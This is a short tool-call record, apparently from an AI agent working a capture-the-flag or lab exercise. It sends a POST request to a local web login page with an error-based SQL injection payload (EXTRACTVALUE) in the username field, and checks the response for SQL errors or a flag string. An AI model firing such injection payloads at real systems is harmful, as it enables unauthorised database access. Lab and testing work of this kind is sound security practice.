# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, retry if timeout","directly_call_identifier":"post_err_sqli_extractvalue","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT 1)))-- \u0026password=test","redirect-times":0,"regexp-match":"You have an error in your SQL syntax|flag\\{[^}]+\\}|EXTRACTVALUE","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32860/index.php"},"identifier":"post_err_sqli_extractvalue","next_movements":[],"server_name":""}
```

